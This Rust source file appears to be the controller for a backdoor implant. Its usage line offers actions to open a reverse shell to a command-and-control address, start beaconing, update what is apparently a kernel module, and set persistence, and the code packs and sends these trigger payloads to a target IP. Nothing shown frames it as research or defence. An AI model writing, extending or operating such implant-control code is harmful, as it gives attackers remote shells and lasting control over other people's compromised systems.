mod trigger;

use std::net::Ipv4Addr;
use std::str::FromStr;

use trigger::{revshell_payload, send_trigger, ActionKind, DEFAULT_PORT};

fn hex_decode(s: &str) -> Vec<u8> {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len() / 2);
    let mut i = 0;
    while i + 1 < b.len() {
        let hi = (b[i] as char).to_digit(16);
        let lo = (b[i + 1] as char).to_digit(16);
        if let (Some(h), Some(l)) = (hi, lo) {
            out.push(((h << 4) | l) as u8);
        }
        i += 2;
    }
    out
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        eprintln!("usage: {} <dst_ip> <action> [arg]", args[0]);
        eprintln!("actions: revshell <c2_ip[:port]> | beacon | update | persist | test [hex]");
        return;
    }

    let dst = Ipv4Addr::from_str(&args[1]).expect("bad destination ip");
    let action = match args[2].as_str() {
        "revshell" => ActionKind::RevShell,
        "beacon" => ActionKind::BeaconStart,
        "update" => ActionKind::UpdateLkm,
        "persist" => ActionKind::Persistence,
        _ => ActionKind::Test,
    };

    let payload = match action {
        ActionKind::RevShell => {
            let c2 = args.get(3).map(String::as_str).unwrap_or("127.0.0.1");
            let (ip, port) = match c2.split_once(':') {
                Some((ip, p)) => (Ipv4Addr::from_str(ip).expect("bad c2 ip"), p.parse().unwrap_or(DEFAULT_PORT)),
                None => (Ipv4Addr::from_str(c2).expect("bad c2 ip"), DEFAULT_PORT),
            };
            revshell_payload(ip, port)
        }
        _ => args.get(3).map(|s| hex_decode(s)).unwrap_or_default(),
    };

    if let Err(e) = send_trigger(dst, action, &payload) {
        eprintln!("send failed: {}", e);
    }
}
